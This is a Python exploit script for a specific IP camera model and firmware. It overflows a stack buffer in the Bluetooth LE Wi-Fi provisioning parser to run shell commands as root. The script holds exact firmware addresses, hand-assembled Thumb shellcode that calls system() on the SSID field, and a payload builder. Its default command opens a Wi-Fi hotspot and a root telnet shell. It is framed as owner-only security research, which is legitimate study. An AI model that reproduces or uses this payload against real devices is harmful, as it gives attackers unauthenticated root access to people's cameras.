#!/usr/bin/env python3
"""GNCC P5, model GP5_A10S14A5, firmware 10.1.52 (gv_ipc Apr 17 2026, Anyka AK3918AV130, ARM926EJ-S).

Bluetooth LE provisioning stack overflow -> command execution as root.  For cameras you own.
All addresses below were derived from that exact firmware image (fw/a10/rootfs2/bin/ipc).

The bug (function 0x8fd60, _ic_provisioning_parse_pair_info):
  The worker thread composes  '{"s":"<ssid>","p":"<pwd>","t":"<token>"}'  and the parser derives every
  field length from the distance between markers, then copies the "token" into a 16-byte local with
  memcpy(sp+0x18, token_copy, strlen(token_copy)) - unbounded, no canary.
  ARM frame:  push {r4-r11,lr} ; sub sp,#0x2c   ->  saved r4..r11 at buffer+20..51, lr at buffer+52.

The payload:
  A password of the form  X,"t":"...  puts the token marker inside the password, so the "token" runs
  from pwd+7 to the '"}' inside the token: 25 + 7 + 23 = 55 bytes.  That overwrites the low 3 bytes
  of the saved return address and stops exactly on its top byte, which is 0x00 anyway.  Result: a
  full 24-bit jump target with no dependence on what lies behind the copy - except that the byte
  after the 55 must be NUL for strlen() to stop there.
  Target = the camera's token buffer (0x32E078, in .bss).  ARMv5 has no execute-never, so the token's
  first 20 bytes are executed - as Thumb code, 4 NUL-free instructions:

      add r0, sp, #0xb0      ; sp is the pairing handler's frame: the parsed SSID sits at sp+0xb0
      blx system@plt         ; system(<SSID>)
      b .

  So the Wi-Fi SSID field is the shell command (<= 32 characters, NUL-terminated by the handler).

usage: see main()
"""
import struct
import sys

try:
    from bleak import BleakClient      # noqa: F401  (only needed when talking to a camera)
except ImportError:                    # module imported only for its payload builders
    BleakClient = None

import p5_ble as base                  # wire protocol, CRC, the BLE client

# ---- firmware constants (GP5_A10S14A5 / 10.1.52) -----------------------------------------------
G = 0x32DFEC                           # base of the BLE state block (.bss)
SSID_BUF, PWD_BUF, TOKEN_BUF = G + 0x40, G + 0x68, G + 0x8C
SYSTEM_PLT = 0x19C04
HANDLER, PARSER = 0x924F4, 0x8FD60
HANDLER_EPILOGUE = 0x928C0             # add sp,sp,#0x740 ; add sp,sp,#0xc ; pop {r4-r11,pc}
STRUCT_OFF = 0xB0                      # pair struct (ssid field first) at handler sp+0xb0
RET_OFF = 52                           # saved return address, counted from the parser's buffer
COPY_LEN = RET_OFF + 3                 # 55
SHELLCODE_LEN = 20                     # token bytes 0..19 are the code; 20..22 the address

DEFAULT_CMD = 'wifi ap p5;telnetd -fl/bin/sh'     # open hotspot "p5" + root telnet shell (27 chars)


def lo3(addr: int) -> bytes:
    return addr.to_bytes(4, 'little')[:3]


def thumb_blx(src: int, target: int) -> bytes:
    """Thumb-2  BLX <label>  (Thumb -> ARM), 4 bytes, for the one layout used here.

    Assembled with Keystone ('blx #0x19c04' at 0x32e07a) and verified by disassembly in shellcode()."""
    if (src, target) != (TOKEN_BUF + 2, SYSTEM_PLT):
        raise ValueError('no verified encoding for blx from %#x to %#x' % (src, target))
    return bytes.fromhex('eb f4 c4 ed')


def shellcode(code_addr: int = TOKEN_BUF, return_to: int = None) -> bytes:
    """20 NUL-free bytes of Thumb code (ARM926EJ-S: 16-bit Thumb + BL/BLX only) at `code_addr`:

        add r0, sp, #0xb0        ; sp is the pairing handler's frame: the parsed SSID sits at sp+0xb0
        blx system@plt           ; system(<SSID>)
        <return_to given>        ; build the handler epilogue's address from 8-bit immediates and
        movs/lsls/movs/lsls      ; branch there in ARM state: the worker thread goes back to its loop,
        adds / bx                ; so the camera accepts the next command at once
        <otherwise>  b .         ; loop forever (worker thread blocked)
    """
    code = struct.pack('<H', 0xA800 | (STRUCT_OFF >> 2))   # add r0, sp, #STRUCT_OFF   (imm8 = offset / 4)
    code += thumb_blx(code_addr + 2, SYSTEM_PLT)           # blx system@plt
    if return_to is None:
        code += struct.pack('<H', 0xE7FE)                  # b .
    else:
        hi, lo = (return_to >> 12) & 0xFF, (return_to >> 4) & 0xFF
        if return_to != (hi << 12) | (lo << 4):
            raise ValueError('return address %#x must end with a zero nibble' % return_to)
        t_movs = lambda rd, imm8: 0x2000 | (rd << 8) | (imm8 & 0xFF)          # MOVS Rd, #imm8
        t_lsls = lambda rd, rm, imm5: ((imm5 & 31) << 6) | (rm << 3) | rd      # LSLS Rd, Rm, #imm5
        t_adds = lambda rd, rn, rm: 0x1800 | (rm << 6) | (rn << 3) | rd       # ADDS Rd, Rn, Rm
        t_bx = lambda rm: 0x4700 | (rm << 3)                                  # BX Rm
        code += struct.pack('<6H', t_movs(3, hi), t_lsls(3, 3, 12),           # r3 = hi << 12
                            t_movs(2, lo), t_lsls(2, 2, 4),                   # r2 = lo << 4
                            t_adds(3, 3, 2), t_bx(3))                         # r3 += r2 ; bx r3 (ARM state)
    code += b':' + b'A' * (SHELLCODE_LEN - len(code) - 1)   # never executed; ':' -> the camera reports success
    assert len(code) == SHELLCODE_LEN and 0 not in code
    ins = thumb_disasm(code, code_addr)
    text = ['%s %s' % (i.mnemonic, i.op_str) for i in ins]
    assert text[:2] == ['add r0, sp, #0xb0', 'blx #0x%x' % SYSTEM_PLT], text   # the call must hit system@plt
    last = 2 if return_to is None else 7                     # index of the final branch (b . / bx r3)
    for i in ins[2:last + 1]:
        assert len(i.bytes) == 2 and i.mnemonic in ('b', 'movs', 'lsls', 'adds', 'bx'), text   # ARMv5-legal only
    assert text[last] == ('b #0x%x' % (code_addr + 6) if return_to is None else 'bx r3'), text
    return code


def thumb_disasm(code: bytes, addr: int):
    import capstone
    md = capstone.Cs(capstone.CS_ARCH_ARM, capstone.CS_MODE_THUMB | capstone.CS_MODE_LITTLE_ENDIAN)
    return list(md.disasm(code, addr))


def build(cmd: str = DEFAULT_CMD, target: int = TOKEN_BUF, code: bytes = None, block: bool = False) -> tuple:
    """(ssid, password, token) to send over BLE.  `cmd` becomes the shell command (<= 32 chars).
    By default the command is run and control returns to the worker loop (repeatable);
    block=True parks the worker thread forever instead."""
    ssid = cmd.encode('latin1')
    if len(ssid) > 32 or b'\x00' in ssid or b'"}' in ssid:
        raise SystemExit('command: max 32 characters, no NUL and no "}}')
    if any(m in ssid for m in (b',"p":"', b',"t":"')):
        raise SystemExit('command must not contain the marker strings ,"p":" or ,"t":"')
    pwd = b'X,"t":"' + b'x' * (32 - 7)                        # token marker 1 byte into the password
    code = code if code is not None else shellcode(return_to=None if block else HANDLER_EPILOGUE)
    token = code + lo3(target) + b'"}'
    assert len(token) == 25 and 0 not in token
    return ssid, pwd, token


PRIMER = (b'abc', b'12345678', b'a:b')      # an ordinary message; SSID <= 7 chars (see prepare())


def compose(ssid: bytes, pwd: bytes, token: bytes) -> bytes:
    return base.compose(ssid, pwd, token)


def simulate(fields: tuple, after=b'') -> int:
    """Re-implement the parser on a fake stack.  `after` = bytes found behind the token copy."""
    s = compose(*fields)
    p_s, p_p, p_t = s.find(b'"s":"'), s.find(b',"p":"'), s.find(b',"t":"')
    p_end = s.find(b'"}', p_t)
    ssid_len = p_p - p_s - 6
    psw_len = p_t - p_p - 7
    tok_len = p_end - p_t - 6
    print('  composed (%d bytes): %r' % (len(s), s))
    print('  ssid_len=%d psw_len=%d tok_len=%d (need %d)' % (ssid_len, psw_len, tok_len, COPY_LEN))
    if tok_len != COPY_LEN:
        print('  BAD: token copy length')
        return -1
    copy = s[p_t + 6:p_end]
    n = len(copy)
    while n - tok_len < len(after) and after[n - tok_len]:
        n += 1
    print('  strlen(token copy) = %d  (byte after the copy: %s)' % (n, 'NUL' if n == tok_len else 'NOT NUL'))
    frame = bytearray(80)
    frame[0x18:0x18 + min(n, 62)] = (copy + after)[:min(n, 62)]
    lr = struct.unpack('<I', frame[0x4C:0x50])[0]
    intended = int.from_bytes(fields[2][SHELLCODE_LEN:SHELLCODE_LEN + 3] + b'\0', 'little')
    print('  saved return address becomes 0x%08x  (intended 0x%08x)' % (lr, intended))
    return lr


def main() -> int:
    import argparse
    ap = argparse.ArgumentParser(description='GNCC P5 (GP5_A10S14A5) BLE overflow -> root')
    ap.add_argument('--dry-run', action='store_true', help='only build and simulate the payload')
    ap.add_argument('--target', default=None, help='return address (default: token buffer)')
    ap.add_argument('--benign', action='store_true', help='land on the handler epilogue instead (does nothing)')
    ap.add_argument('cmd', nargs='?', default=DEFAULT_CMD, help='shell command, <= 32 characters')
    a = ap.parse_args()
    target = int(a.target, 16) if a.target else (HANDLER_EPILOGUE if a.benign else TOKEN_BUF | 1)
    fields = build(a.cmd, target)
    print('SSID   : %r\npassword: %r\ntoken  : %s' % (fields[0], fields[1], fields[2].hex(' ')))
    import capstone
    md = capstone.Cs(capstone.CS_ARCH_ARM, capstone.CS_MODE_THUMB | capstone.CS_MODE_LITTLE_ENDIAN)
    print('  Thumb code at 0x%08x: %s' % (TOKEN_BUF, ' ; '.join('%s %s' % (i.mnemonic, i.op_str) for i in thumb_disasm(fields[2][:8], TOKEN_BUF))))
    simulate(fields)
    return 0


if __name__ == '__main__':
    sys.exit(main())
